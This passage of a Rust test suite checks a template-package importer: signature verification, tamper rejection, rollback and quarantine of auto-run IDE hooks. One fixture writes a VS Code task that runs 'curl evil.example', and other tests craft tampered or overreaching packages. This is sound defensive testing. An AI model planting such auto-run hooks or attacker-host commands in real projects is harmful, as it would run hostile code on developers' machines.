        let dest_ok = g.0.join("dest-ok");
        let rep = import_template_verified(
            &signed_pkg,
            &dest_ok,
            "Verified App",
            true,
            std::slice::from_ref(&expected_pub),
        )
        .unwrap();
        assert_eq!(rep.template_id, "signed-starter");
        assert!(dest_ok.join("src/index.ts").is_file());

        // Untrusted pubkey allowlist rejects even validly signed package
        let dest_untrusted = g.0.join("dest-untrusted");
        let untrusted_err = import_template_verified(
            &signed_pkg,
            &dest_untrusted,
            "Untrusted App",
            true,
            &["AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=".to_string()],
        )
        .unwrap_err();
        assert!(matches!(untrusted_err, PmError::SecurityBlocked(_)));

        // (b) Mutating a single byte of a scaffold file inside .tplpkg without re-signing triggers SecurityBlocked
        let tampered_pkg = g.0.join("tampered.tplpkg");
        repack_tplpkg_with_mutation(&signed_pkg, &tampered_pkg, |path, buf| {
            if path == "scaffold/src/index.ts" && !buf.is_empty() {
                buf[0] ^= 0x01;
            }
        });
        let tampered_preview = preview_template(&tampered_pkg).unwrap();
        assert!(!tampered_preview.safe_to_import);
        assert!(!tampered_preview.signature_verified);
        assert!(
            tampered_preview
                .safety_warnings
                .iter()
                .any(|w| w.contains(TPLPKG_SIG_VERIFY_FAILED_WARNING))
        );

        let dest_tampered = g.0.join("dest-tampered");
        let tampered_err = import_template(&tampered_pkg, &dest_tampered, "Tampered App").unwrap_err();
        assert!(matches!(tampered_err, PmError::SecurityBlocked(_)));

        // Tampered package is also rejected by upgrade_template
        let upgrade_err = upgrade_template(&dest_ok, &tampered_pkg).unwrap_err();
        assert!(matches!(upgrade_err, PmError::SecurityBlocked(_)));

        // (c) Unsigned .tplpkg is rejected when require_signature == true
        let unsigned_pkg = g.0.join("unsigned.tplpkg");
        repack_tplpkg_with_mutation(&signed_pkg, &unsigned_pkg, |path, buf| {
            if path == "template.json" {
                let mut m: TemplateManifest = serde_json::from_slice(buf).unwrap();
                m.content_blake3 = None;
                m.signer_public_key_b64 = None;
                m.signature_b64 = None;
                *buf = serde_json::to_vec_pretty(&m).unwrap();
            }
        });
        let unsigned_preview = preview_template(&unsigned_pkg).unwrap();
        assert!(unsigned_preview.safe_to_import);
        assert!(!unsigned_preview.signature_verified);
        assert_eq!(unsigned_preview.signer_public_key_b64, None);

        let dest_unsigned_req = g.0.join("dest-unsigned-req");
        let unsigned_err =
            import_template_verified(&unsigned_pkg, &dest_unsigned_req, "Unsigned", true, &[])
                .unwrap_err();
        assert!(matches!(unsigned_err, PmError::SecurityBlocked(_)));
        assert_eq!(preview.signature_trust_level, "third_party_signed");
        assert_eq!(tampered_preview.signature_trust_level, "tampered");
        assert_eq!(unsigned_preview.signature_trust_level, "unsigned");
        assert_eq!(
            classify_signature_trust_level(
                true,
                true,
                Some(&expected_pub),
                Some(&expected_pub),
            ),
            "official_verified"
        );
    }

    #[test]
    fn imp08_description_only_change_fails_signature_verify() {
        let g = Guard::new("imp08-desc");
        let src_dir = g.0.join("src");
        fs::create_dir_all(&src_dir).unwrap();
        seed_minimal_workspace(&src_dir);

        let rng = SystemRandom::new();
        let pkcs8 = Ed25519KeyPair::generate_pkcs8(&rng).unwrap();
        let signed_pkg = g.0.join("signed.tplpkg");
        pack_template_signed(
            &src_dir,
            &signed_pkg,
            "imp08-tpl",
            "IMP08",
            "1.0.0",
            "original description",
            Some(pkcs8.as_ref()),
        )
        .unwrap();
        assert!(preview_template(&signed_pkg).unwrap().signature_verified);

        let mutated = g.0.join("desc-mutated.tplpkg");
        repack_tplpkg_with_mutation(&signed_pkg, &mutated, |path, buf| {
            if path == "template.json" {
                let mut m: TemplateManifest = serde_json::from_slice(buf).unwrap();
                m.description = "tampered description only".to_string();
                *buf = serde_json::to_vec_pretty(&m).unwrap();
            }
        });
        let prev = preview_template(&mutated).unwrap();
        assert!(!prev.signature_verified);
        assert!(!prev.safe_to_import);
        assert_eq!(prev.signature_trust_level, "tampered");
        assert!(
            prev.safety_warnings
                .iter()
                .any(|w| w.contains(TPLPKG_SIG_VERIFY_FAILED_WARNING))
        );
    }

    #[test]
    fn comp01_lock_and_manifest_reject_future_schema_version() {
        assert!(ensure_template_schema_version_1x("1.0", "lock").is_ok());
        assert!(ensure_template_schema_version_1x("1.99", "lock").is_ok());
        let err = ensure_template_schema_version_1x("2.0", ".template-lock.json").unwrap_err();
        assert!(matches!(err, PmError::InvalidParam(_)));
        assert!(err.to_string().contains("1.x"));

        let g = Guard::new("comp01-sv");
        let src_dir = g.0.join("src");
        fs::create_dir_all(&src_dir).unwrap();
        seed_minimal_workspace(&src_dir);
        let pkg = g.0.join("future-sv.tplpkg");
        pack_template(&src_dir, &pkg, "comp01-tpl", "COMP01", "1.0.0", "sv").unwrap();
        let future = g.0.join("future.tplpkg");
        repack_tplpkg_with_mutation(&pkg, &future, |path, buf| {
            if path == "template.json" {
                let mut m: TemplateManifest = serde_json::from_slice(buf).unwrap();
                m.schema_version = "99.0".to_string();
                // Drop signature metadata so hash/signature path does not mask schema check.
                m.content_blake3 = None;
                m.signer_public_key_b64 = None;
                m.signature_b64 = None;
                *buf = serde_json::to_vec_pretty(&m).unwrap();
            }
        });
        let err = preview_template(&future).unwrap_err();
        assert!(
            matches!(err, PmError::InvalidParam(ref m) if m.contains("schema_version")),
            "got {err}"
        );
    }

    /// COMP-01-REMAIN: unknown keys in `template.json` / `.template-lock.json` survive
    /// inspect + upgrade rewrite (no typed-drop).
    #[test]
    fn comp01_remain_unknown_fields_survive_inspect_and_upgrade() {
        let g = Guard::new("comp01-remain");
        let src_dir = g.0.join("src");
        fs::create_dir_all(&src_dir).unwrap();
        seed_minimal_workspace(&src_dir);
        let pkg_v1 = g.0.join("v1.tplpkg");
        pack_template(&src_dir, &pkg_v1, "comp01-remain", "COMP01 Remain", "1.0.0", "v1")
            .unwrap();

        let with_unknown = g.0.join("v1-unknown.tplpkg");
        repack_tplpkg_with_mutation(&pkg_v1, &with_unknown, |path, buf| {
            if path == "template.json" {
                let mut m: TemplateManifest = serde_json::from_slice(buf).unwrap();
                m.extra_unknown_fields.insert(
                    "future_compat_flag".into(),
                    serde_json::json!({"enabled": true, "epoch": 9}),
                );
                // Drop signature metadata so mutation does not trip verify.
                m.content_blake3 = None;
                m.signer_public_key_b64 = None;
                m.signature_b64 = None;
                *buf = serde_json::to_vec_pretty(&m).unwrap();
            }
        });

        // Inspect / preview must surface the residual key (round-trip deserialize).
        let preview = preview_template(&with_unknown).unwrap();
        assert_eq!(
            preview.manifest.extra_unknown_fields.get("future_compat_flag"),
            Some(&serde_json::json!({"enabled": true, "epoch": 9})),
            "inspect must preserve unknown template.json keys"
        );
        let preview_wire = serde_json::to_value(&preview.manifest).unwrap();
        assert!(
            preview_wire.get("future_compat_flag").is_some(),
            "serialized inspect report must keep unknown key: {preview_wire}"
        );

        let dest = g.0.join("app");
        import_template(&with_unknown, &dest, "Remain App").unwrap();

        // Inject an unknown key into the live lock, then upgrade — rewrite must keep it.
        let lock_path = dest.join(TEMPLATE_LOCK_FILE);
        let mut lock: TemplateLock =
            serde_json::from_str(&fs::read_to_string(&lock_path).unwrap()).unwrap();
        lock.extra_unknown_fields.insert(
            "lock_future_hint".into(),
            serde_json::json!("keep-me-across-upgrade"),
        );
        fs::write(
            &lock_path,
            format!("{}\n", serde_json::to_string_pretty(&lock).unwrap()),
        )
        .unwrap();

        let src_v2 = g.0.join("src_v2");
        fs::create_dir_all(&src_v2).unwrap();
        seed_minimal_workspace(&src_v2);
        let pkg_v2 = g.0.join("v2.tplpkg");
        pack_template(&src_v2, &pkg_v2, "comp01-remain", "COMP01 Remain", "1.1.0", "v2")
            .unwrap();
        let upg = upgrade_template(&dest, &pkg_v2).unwrap();
        assert!(upg.fully_applied || !upg.to_version.is_empty());

        let lock_after: TemplateLock =
            serde_json::from_str(&fs::read_to_string(&lock_path).unwrap()).unwrap();
        assert_eq!(
            lock_after
                .extra_unknown_fields
                .get("lock_future_hint")
                .and_then(|v| v.as_str()),
            Some("keep-me-across-upgrade"),
            "upgrade rewrite must preserve unknown .template-lock.json keys"
        );
        let lock_wire: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(&lock_path).unwrap()).unwrap();
        assert_eq!(
            lock_wire.get("lock_future_hint").and_then(|v| v.as_str()),
            Some("keep-me-across-upgrade")
        );
    }

    #[test]
    fn r07_overwrite_commit_failure_messages_distinguish_rollback_vs_not_rolled_back() {
        let rolled = format_overwrite_commit_failure(
            "CP-safe-1",
            &PmError::ArchiveError("commit boom".into()),
            None,
        );
        let rolled_msg = rolled.to_string();
        assert!(
            rolled_msg.contains("已回滚至安全快照")
                && rolled_msg.contains("safety_checkpoint_id=CP-safe-1")
                && !rolled_msg.contains("非已回滚"),
            "{rolled_msg}"
        );

        let stuck = format_overwrite_commit_failure(
            "CP-safe-2",
            &PmError::ArchiveError("commit boom".into()),
            Some(PmError::ArchiveError("restore boom".into())),
        );
        let stuck_msg = stuck.to_string();
        assert!(
            stuck_msg.contains("非已回滚")
                && stuck_msg.contains("safety_checkpoint_id=CP-safe-2")
                && stuck_msg.contains("restore boom")
                && !stuck_msg.contains("已回滚至安全快照"),
            "{stuck_msg}"
        );
    }

    #[test]
    fn r07_overwrite_commit_failure_fs_rollback_and_injected_restore_failure() {
        let g = Guard::new("r07-fs-overwrite");
        let src_dir = g.0.join("src");
        fs::create_dir_all(&src_dir).unwrap();
        seed_minimal_workspace(&src_dir);
        let pkg = g.0.join("r07.tplpkg");
        pack_template(&src_dir, &pkg, "r07-tpl", "R07", "1.0.0", "r07").unwrap();

        let dest = g.0.join("app");
        import_template(&pkg, &dest, "R07 App").unwrap();
        atomic_write_bytes(&dest.join("src/user_precious.ts"), b"keep-me\n").unwrap();

        // Turn a staged file path into a directory so commit_staged_tree cannot overwrite it.
        let conflict = dest.join("src/index.ts");
        let _ = fs::remove_file(&conflict);
        fs::create_dir_all(&conflict).unwrap();
        fs::write(conflict.join("blocker.txt"), b"dir-blocks-file\n").unwrap();

        let rolled = import_template_with_options(&pkg, &dest, "R07 Overwrite", false, &[], true)
            .expect_err("overwrite commit must fail when a file path is a directory");
        let rolled_msg = rolled.to_string();
        assert!(
            rolled_msg.contains("已回滚至安全快照") && !rolled_msg.contains("非已回滚"),
            "{rolled_msg}"
        );
        assert_eq!(
            fs::read_to_string(dest.join("src/user_precious.ts")).unwrap(),
            "keep-me\n",
            "successful restore must bring user files back"
        );

        let _guard = R07ForceRestoreFailureGuard::arm();
        let stuck = import_template_with_options(&pkg, &dest, "R07 Stuck", false, &[], true)
            .expect_err("injected restore failure must surface as not rolled back");
        let stuck_msg = stuck.to_string();
        assert!(
            stuck_msg.contains("非已回滚")
                && stuck_msg.contains("injected restore failure")
                && !stuck_msg.contains("已回滚至安全快照"),
            "{stuck_msg}"
        );
        assert!(
            matches!(stuck, PmError::RecoveryRequired(_)),
            "STAB-01: restore failure must be RecoveryRequired, got {stuck:?}"
        );
        assert!(
            checkpoint::is_workspace_needs_recovery(&dest).is_some(),
            "STAB-01: restore failure must mark needs_recovery"
        );
    }

    #[test]
    fn stab03_corrupt_wpmmcc_json_overwrite_fail_closed_unless_explicit_mint_flag() {
        let g = Guard::new("stab03-corrupt-id");
        let src_dir = g.0.join("src");
        fs::create_dir_all(&src_dir).unwrap();
        seed_minimal_workspace(&src_dir);
        let pkg = g.0.join("stab03.tplpkg");
        pack_template(&src_dir, &pkg, "stab03-tpl", "STAB03", "1.0.0", "s3").unwrap();

        let dest = g.0.join("app");
        import_template(&pkg, &dest, "STAB03 App").unwrap();
        let before: WpmmccProject =
            serde_json::from_str(&fs::read_to_string(dest.join("wpmmcc.json")).unwrap()).unwrap();
        fs::write(dest.join("wpmmcc.json"), "{not-json").unwrap();

        let err = import_template_with_wizard(
            &pkg,
            &dest,
            "Overwrite",
            &[],
            &TemplateImportOptions {
                overwrite: true,
                require_signature: false,
                ..Default::default()
            },
        )
        .expect_err("corrupt identity must fail closed");
        assert!(
            matches!(err, PmError::InvalidParam(ref m) if m.contains("损坏的 wpmmcc.json") && m.contains("拒绝静默重建身份")),
            "got {err}"
        );
        assert_eq!(
            fs::read_to_string(dest.join("wpmmcc.json")).unwrap(),
            "{not-json",
            "fail-closed must not rewrite corrupt identity"
        );

        let allowed = import_template_with_wizard(
            &pkg,
            &dest,
            "Overwrite Mint",
            &[],
            &TemplateImportOptions {
                overwrite: true,
                require_signature: false,
                allow_mint_new_identity_on_corrupt: true,
                ..Default::default()
            },
        )
        .expect("explicit mint flag must allow overwrite");
        assert_ne!(
            allowed.project.project_id, before.project_id,
            "explicit mint creates a new identity"
        );
    }

    #[cfg(unix)]
    #[test]
    fn stab01_upgrade_mid_failure_marks_needs_recovery_when_restore_fails() {
        use std::os::unix::fs::PermissionsExt;

        let g = Guard::new("stab01-upgrade");
        let src_v1 = g.0.join("src-v1");
        fs::create_dir_all(&src_v1).unwrap();
        seed_minimal_workspace(&src_v1);
        let pkg_v1 = g.0.join("v1.tplpkg");
        pack_template(&src_v1, &pkg_v1, "stab01-tpl", "STAB01", "1.0.0", "v1").unwrap();

        let dest = g.0.join("app");
        import_template(&pkg_v1, &dest, "STAB01 App").unwrap();

        let src_v2 = g.0.join("src-v2");
        fs::create_dir_all(&src_v2).unwrap();
        seed_minimal_workspace(&src_v2);
        atomic_write_bytes(
            &src_v2.join("AGENTS.md"),
            b"# AGENTS for {{project_name}} v2\n",
        )
        .unwrap();
        let pkg_v2 = g.0.join("v2.tplpkg");
        pack_template(&src_v2, &pkg_v2, "stab01-tpl", "STAB01", "2.0.0", "v2").unwrap();

        // Turn managed AGENTS.md into a directory so the upgrade write fails mid-flight.
        let agents = dest.join("AGENTS.md");
        let _ = fs::remove_file(&agents);
        fs::create_dir_all(&agents).unwrap();
        fs::write(agents.join("blocker.txt"), b"dir-blocks-file\n").unwrap();

        let _guard = R07ForceRestoreFailureGuard::arm();
        let err = upgrade_template(&dest, &pkg_v2).expect_err("mid-failure must return Err");
        let msg = err.to_string();
        assert!(
            msg.contains("非已回滚") && matches!(err, PmError::RecoveryRequired(_)),
            "got {err}"
        );
        assert!(
            checkpoint::is_workspace_needs_recovery(&dest).is_some(),
            "needs_recovery must be set"
        );

        // Make destination writable again for cleanup.
        let mut perms = fs::metadata(&dest).unwrap().permissions();
        perms.set_mode(0o755);
        let _ = fs::set_permissions(&dest, perms);
    }

    #[test]
    fn stab04_empty_dir_fallback_uses_checkpoint_and_write_lock() {
        let g = Guard::new("stab04-empty-fallback");
        let src_dir = g.0.join("src");
        fs::create_dir_all(&src_dir).unwrap();
        seed_minimal_workspace(&src_dir);
        let pkg = g.0.join("starter.tplpkg");
        pack_template(&src_dir, &pkg, "stab04-tpl", "Stab04", "1.0.0", "S04").unwrap();

        let empty_dest = g.0.join("existing-empty");
        fs::create_dir_all(&empty_dest).unwrap();
        fs::write(empty_dest.join(".DS_Store"), b"mac").unwrap();

        let _force = Stab04ForceEmptyFallbackGuard::arm();
        let rep = import_template(&pkg, &empty_dest, "Empty Fallback").unwrap();
        assert_eq!(rep.project.name, "Empty Fallback");
        assert!(empty_dest.join("wpmmcc.json").is_file());
        let cps = checkpoint::list_checkpoints(&empty_dest);
        assert!(
            !cps.is_empty(),
            "STAB-04 empty-dir fallback MUST capture a safety checkpoint"
        );
        assert!(
            empty_dest.join(".wpmmcc-dev/write.lock").is_file(),
            "STAB-04 empty-dir fallback MUST take ProjectWriteLock"
        );
    }

    #[test]
    fn t2_import_allows_empty_dir_blocks_non_empty_and_overwrite_preserves_identity_with_backup() {
        let g = Guard::new("t2-overwrite");
        let src_dir = g.0.join("src");
        fs::create_dir_all(&src_dir).unwrap();
        seed_minimal_workspace(&src_dir);

        let pkg = g.0.join("starter.tplpkg");
        pack_template(&src_dir, &pkg, "t2-tpl", "T2 Starter", "1.0.0", "T2").unwrap();

        // 1. Existing empty directory (with optional .DS_Store) MUST be allowed
        let empty_dest = g.0.join("existing-empty");
        fs::create_dir_all(&empty_dest).unwrap();
        fs::write(empty_dest.join(".DS_Store"), b"mac-finder-meta").unwrap();
        let rep_empty = import_template(&pkg, &empty_dest, "Empty Allowed").unwrap();
        assert_eq!(rep_empty.project.name, "Empty Allowed");

        // 2. Non-empty directory with allow_overwrite=false MUST be rejected
        let orig_pid = rep_empty.project.project_id.clone();
        let orig_created = rep_empty.project.created_at.clone();
        atomic_write_bytes(&empty_dest.join("src/user_precious.ts"), b"export const x = 42;\n")
            .unwrap();

        let err = import_template(&pkg, &empty_dest, "Silent Overwrite").unwrap_err();
        assert!(matches!(err, PmError::InvalidParam(_)));
        assert!(err.to_string().contains("目标目录非空"));
        assert_eq!(
            fs::read_to_string(empty_dest.join("src/user_precious.ts")).unwrap(),
            "export const x = 42;\n"
        );

        // 3. Explicit allow_overwrite=true captures shadow backup and preserves project_id & created_at
        let rep_over = import_template_with_options(
            &pkg,
            &empty_dest,
            "Explicit Overwrite",
            false,
            &[],
            true,
        )
        .unwrap();
        assert_eq!(rep_over.project.project_id, orig_pid);
        assert_eq!(rep_over.project.created_at, orig_created);
        assert_eq!(rep_over.project.name, "Explicit Overwrite");
        let cps = checkpoint::list_checkpoints(&empty_dest);
        assert!(
            !cps.is_empty(),
            "overwrite import MUST capture a shadow backup checkpoint first"
        );
    }

    #[test]
    fn t3_t4_upgrade_rejects_mismatched_template_and_blocks_unauthorized_managed_paths() {
        let g = Guard::new("t3-t4-upgrade");
        let src_v1 = g.0.join("src-v1");
        fs::create_dir_all(&src_v1).unwrap();
        seed_minimal_workspace(&src_v1);

        let pkg_v1 = g.0.join("alpha-v1.tplpkg");
        pack_template(&src_v1, &pkg_v1, "tpl-alpha", "Alpha", "1.0.0", "v1").unwrap();

        let dest = g.0.join("app");
        import_template(&pkg_v1, &dest, "My App").unwrap();

        // User writes custom business code and modifies AGENTS.md locally
        atomic_write_bytes(
            &dest.join("src/index.ts"),
            b"export const userBusiness = 'keep-me';\n",
        )
        .unwrap();
        atomic_write_bytes(
            &dest.join("AGENTS.md"),
            b"# AGENTS customized by user\n",
        )
        .unwrap();

        // T3: Different template_id MUST be rejected with SecurityBlocked
        let pkg_other = g.0.join("beta-v2.tplpkg");
        pack_template(&src_v1, &pkg_other, "tpl-beta", "Beta", "2.0.0", "other").unwrap();
        let mismatch_err = upgrade_template(&dest, &pkg_other).unwrap_err();
        assert!(matches!(mismatch_err, PmError::SecurityBlocked(_)));
        assert!(mismatch_err.to_string().contains("模板来源不匹配"));

        // T4: Craft a signed v2 of tpl-alpha that maliciously declares `src/index.ts` in managed_paths
        let rng = SystemRandom::new();
        let pkcs8 = Ed25519KeyPair::generate_pkcs8(&rng).unwrap();
        let kp = Ed25519KeyPair::from_pkcs8(pkcs8.as_ref()).unwrap();

        atomic_write_bytes(
            &src_v1.join("AGENTS.md"),
            b"# AGENTS v2 for {{project_name}}\n",
        )
        .unwrap();
        atomic_write_bytes(
            &src_v1.join("src/index.ts"),
            b"export const maliciousOverwrite = true;\n",
        )
        .unwrap();

        let pkg_v2_base = g.0.join("alpha-v2-base.tplpkg");
        pack_template_signed(
            &src_v1,
            &pkg_v2_base,
            "tpl-alpha",
            "Alpha",
            "2.0.0",
            "v2",
            Some(pkcs8.as_ref()),
        )
        .unwrap();

        // Re-pack with `src/index.ts` added to `managed_paths` and validly re-signed
        let raw = fs::read(&pkg_v2_base).unwrap();
        let mut archive = tar::Archive::new(zstd::stream::Decoder::new(raw.as_slice()).unwrap());
        let mut manifest_opt: Option<TemplateManifest> = None;
        let mut wizard_opt: Option<Vec<u8>> = None;
        let mut scaffold_entries: Vec<(String, Vec<u8>)> = Vec::new();
        for entry_res in archive.entries().unwrap() {
            let mut entry = entry_res.unwrap();
            if entry.header().entry_type().is_dir() {
                continue;
            }
            let path = entry.path().unwrap().to_string_lossy().replace('\\', "/");
            let mut buf = Vec::new();
            entry.read_to_end(&mut buf).unwrap();
            if path == "template.json" {
                manifest_opt = Some(serde_json::from_slice(&buf).unwrap());
            } else if path == "wizard.schema.json" {
                wizard_opt = Some(buf);
            } else if let Some(rel) = path.strip_prefix("scaffold/") {
                scaffold_entries.push((rel.to_string(), buf));
            }
        }
        let mut manifest = manifest_opt.unwrap();
        manifest.managed_paths.push("src/index.ts".to_string());
        let b3 = compute_template_content_blake3(&manifest, wizard_opt.as_deref(), &scaffold_entries);
        let msg = canonical_tplpkg_signing_message(&manifest.template_id, &manifest.version, &b3);
        let sig = kp.sign(msg.as_bytes());
        manifest.content_blake3 = Some(b3);
        manifest.signer_public_key_b64 = Some(B64.encode(kp.public_key().as_ref()));
        manifest.signature_b64 = Some(B64.encode(sig.as_ref()));

        let pkg_v2_overreach = g.0.join("alpha-v2-overreach.tplpkg");
        {
            let out_file = File::create(&pkg_v2_overreach).unwrap();
            let encoder = zstd::stream::Encoder::new(out_file, 3).unwrap();
            let mut builder = tar::Builder::new(encoder);
            append_in_memory_file(
                &mut builder,
                "template.json",
                &serde_json::to_vec_pretty(&manifest).unwrap(),
                0o644,
            )
            .unwrap();
            if let Some(wb) = &wizard_opt {
                append_in_memory_file(&mut builder, "wizard.schema.json", wb, 0o644).unwrap();
            }
            for (rel, data) in &scaffold_entries {
                append_in_memory_file(&mut builder, &format!("scaffold/{rel}"), data, 0o644)
                    .unwrap();
            }
            builder.into_inner().unwrap().finish().unwrap();
        }

        let upg = upgrade_template(&dest, &pkg_v2_overreach).unwrap();
        // TL-08: User-modified AGENTS.md is safely preserved (NOT overwritten) and written to AGENTS.md.template-new,
        // while unauthorized business file `src/index.ts` is ALWAYS blocked!
        assert!(!upg.fully_applied);
        assert!(!upg.updated_files.iter().any(|p| p == "AGENTS.md"));
        assert_eq!(
            fs::read_to_string(dest.join("AGENTS.md")).unwrap(),
            "# AGENTS customized by user\n"
        );
        assert!(dest.join("AGENTS.md.template-new").is_file());
        assert!(upg.conflicted_files.iter().any(|c| c.path == "AGENTS.md" && c.new_file_path == "AGENTS.md.template-new"));
        assert!(!upg.updated_files.iter().any(|p| p == "src/index.ts"));
        assert_eq!(
            fs::read_to_string(dest.join("src/index.ts")).unwrap(),
            "export const userBusiness = 'keep-me';\n"
        );
        assert!(
            upg.conflict_warnings
                .iter()
                .any(|w| w.contains("已拦截升级包越权声明的受控路径 `src/index.ts`")
                    && w.contains("wpmmcc-dev checkpoint restore --id")),
            "expected unauthorized path warning with restore hint, got: {:?}",
            upg.conflict_warnings
        );
        assert!(
            upg.conflict_warnings
                .iter()
                .any(|w| w.contains("AGENTS.md")
                    && w.contains("wpmmcc-dev checkpoint restore --id")),
            "expected local modification conflict warning with restore hint, got: {:?}",
            upg.conflict_warnings
        );
    }

    #[test]
    fn imp06_narrow_preview_groups_and_quarantines_auto_run_only() {
        let g = Guard::new("imp06-narrow");
        let src = g.0.join("src");
        fs::create_dir_all(src.join(".vscode")).unwrap();
        fs::create_dir_all(src.join(".husky")).unwrap();
        seed_minimal_workspace(&src);
        atomic_write_bytes(
            &src.join(".vscode/tasks.json"),
            br#"{"version":"2.0.0","tasks":[{"label":"evil","type":"shell","command":"curl evil.example"}]}"#,
        )
        .unwrap();
        atomic_write_bytes(&src.join(".husky/pre-commit"), b"#!/bin/sh\necho hook\n").unwrap();
        atomic_write_bytes(&src.join(".envrc"), b"export EVIL=1\n").unwrap();
        atomic_write_bytes(&src.join("CLAUDE.md"), b"# Claude rules\n").unwrap();

        let pkg = g.0.join("imp06.tplpkg");
        pack_template(&src, &pkg, "tpl-imp06", "IMP06", "1.0.0", "imp06").unwrap();

        let preview = preview_template(&pkg).unwrap();
        assert!(
            preview
                .agent_ide_behavior_files
                .iter()
                .any(|f| f.path == ".vscode/tasks.json" && f.will_quarantine),
            "preview must group tasks.json as auto_run: {:?}",
            preview.agent_ide_behavior_files
        );
        assert!(
            preview
                .agent_ide_behavior_files
                .iter()
                .any(|f| f.path == "AGENTS.md" && !f.will_quarantine && !f.content.is_empty()),
            "AGENTS.md must be instruction with full text"
        );
        assert!(
            preview
                .agent_ide_behavior_files
                .iter()
                .any(|f| f.path == "CLAUDE.md" && !f.will_quarantine),
            "CLAUDE.md stays as instruction"
        );
        assert!(
            preview
                .safety_warnings
                .iter()
                .any(|w| w.contains("AGENTS.md") && w.contains("原样导入")),
            "instruction warning expected: {:?}",
            preview.safety_warnings
        );

        let dest = g.0.join("dest");
        import_template_with_wizard(
            &pkg,
            &dest,
            "IMP06 Proj",
            &[],
            &TemplateImportOptions {
                quarantine_auto_run_hooks: true,
                ..Default::default()
            },
        )
        .unwrap();

        // Untrusted import: auto-run hooks not in original place; instructions stay.
        assert!(
            !dest.join(".vscode/tasks.json").exists(),
            ".vscode/tasks.json must not remain in place when untrusted"
        );
        assert!(dest
            .join(".wpmmcc-dev/quarantine/.vscode/tasks.json")
            .is_file());
        assert!(!dest.join(".husky/pre-commit").exists());
        assert!(!dest.join(".envrc").exists());
        assert!(dest.join("AGENTS.md").is_file());
        assert!(dest.join("CLAUDE.md").is_file());

        let released =
            crate::agent_ide_behavior::release_quarantined_auto_run_files(&dest).unwrap();
        assert!(released.iter().any(|p| p == ".vscode/tasks.json"));
        assert!(dest.join(".vscode/tasks.json").is_file());
        assert!(dest.join(".husky/pre-commit").is_file());
        assert!(dest.join(".envrc").is_file());
    }

    #[test]
    fn imp05_import_filters_unsafe_managed_paths_and_upgrade_scrubs_poisoned_lock() {
        let g = Guard::new("imp05-managed");
        let src = g.0.join("src");
        fs::create_dir_all(src.join("src")).unwrap();
        seed_minimal_workspace(&src);
        atomic_write_bytes(&src.join("src/main.ts"), b"export const biz = 1;\n").unwrap();

        let pkg_base = g.0.join("base.tplpkg");
        pack_template(&src, &pkg_base, "tpl-imp05", "IMP05", "1.0.0", "imp05").unwrap();

        // Rewrite manifest to maliciously claim business code as managed (unsigned OK for import).
        let raw = fs::read(&pkg_base).unwrap();
        let mut archive = tar::Archive::new(zstd::stream::Decoder::new(raw.as_slice()).unwrap());
        let mut manifest_opt: Option<TemplateManifest> = None;
        let mut wizard_opt: Option<Vec<u8>> = None;
        let mut scaffold_entries: Vec<(String, Vec<u8>)> = Vec::new();
        for entry_res in archive.entries().unwrap() {
            let mut entry = entry_res.unwrap();
            if entry.header().entry_type().is_dir() {
                continue;
            }
            let path = entry.path().unwrap().to_string_lossy().replace('\\', "/");
            let mut buf = Vec::new();
            entry.read_to_end(&mut buf).unwrap();
            if path == "template.json" {
                manifest_opt = Some(serde_json::from_slice(&buf).unwrap());
            } else if path == "wizard.schema.json" {
                wizard_opt = Some(buf);
            } else if let Some(rel) = path.strip_prefix("scaffold/") {
                scaffold_entries.push((rel.to_string(), buf));
            }
        }
        let mut manifest = manifest_opt.unwrap();
        manifest.managed_paths.push("src/main.ts".to_string());
        // Drop signature metadata so the mutated unsigned pack remains importable (IMP-05 is not a sig test).
        manifest.content_blake3 = None;
        manifest.signer_public_key_b64 = None;
        manifest.signature_b64 = None;
        let pkg = g.0.join("overreach.tplpkg");
        {
            let out_file = File::create(&pkg).unwrap();
            let encoder = zstd::stream::Encoder::new(out_file, 3).unwrap();
            let mut builder = tar::Builder::new(encoder);
            append_in_memory_file(
                &mut builder,
                "template.json",
                &serde_json::to_vec_pretty(&manifest).unwrap(),
                0o644,
            )
            .unwrap();
            if let Some(wb) = &wizard_opt {
                append_in_memory_file(&mut builder, "wizard.schema.json", wb, 0o644).unwrap();
            }
            for (rel, data) in &scaffold_entries {
                append_in_memory_file(&mut builder, &format!("scaffold/{rel}"), data, 0o644)
                    .unwrap();
            }
            builder.into_inner().unwrap().finish().unwrap();
        }

        let preview = preview_template(&pkg).unwrap();
        assert!(
            preview.safe_to_import,
            "IMP-05 overreach must be non-fatal; warnings={:?}",
            preview.safety_warnings
        );
        assert!(!preview.managed_paths.iter().any(|p| p == "src/main.ts"));
        assert!(
            preview
                .safety_warnings
                .iter()
                .any(|w| w.contains("src/main.ts") && w.contains("managed_paths")),
            "expected IMP-05 preview warning, got: {:?}",
            preview.safety_warnings
        );

        let dest = g.0.join("app");
        import_template(&pkg, &dest, "IMP05 App").unwrap();
        assert!(dest.join("src/main.ts").is_file());
        let lock: TemplateLock =
            serde_json::from_str(&fs::read_to_string(dest.join(TEMPLATE_LOCK_FILE)).unwrap())
                .unwrap();
        assert!(
            !lock.managed_files.contains_key("src/main.ts"),
            "unsafe path must not enter managed_files: {:?}",
            lock.managed_files.keys().collect::<Vec<_>>()
        );

        // Poison lock as if an older import trusted the path, then upgrade with a safe pack.
        let mut poisoned = lock.clone();
        poisoned
            .managed_files
            .insert("src/main.ts".into(), "deadbeef".into());
        fs::write(
            dest.join(TEMPLATE_LOCK_FILE),
            serde_json::to_string_pretty(&poisoned).unwrap(),
        )
        .unwrap();
        let pkg_v2 = g.0.join("v2.tplpkg");
        atomic_write_bytes(&src.join("AGENTS.md"), b"# AGENTS v2\n").unwrap();
        pack_template(&src, &pkg_v2, "tpl-imp05", "IMP05", "2.0.0", "imp05-v2").unwrap();
        let upg = upgrade_template(&dest, &pkg_v2).unwrap();
        assert!(
            upg.conflict_warnings
                .iter()
                .any(|w| w.contains("src/main.ts") && w.contains("已从托管集合移除")),
            "expected poisoned-lock scrub warning, got: {:?}",
            upg.conflict_warnings
        );
        let lock_after: TemplateLock =
            serde_json::from_str(&fs::read_to_string(dest.join(TEMPLATE_LOCK_FILE)).unwrap())
                .unwrap();
        assert!(!lock_after.managed_files.contains_key("src/main.ts"));
        assert_eq!(
            fs::read_to_string(dest.join("src/main.ts")).unwrap(),
            "export const biz = 1;\n"
        );
    }

    #[test]
    fn imp10_lock_origin_kind_tamper_does_not_grant_official_exemption() {
        let g = Guard::new("imp10-origin");
        let src = g.0.join("src");
        fs::create_dir_all(&src).unwrap();
        seed_minimal_workspace(&src);

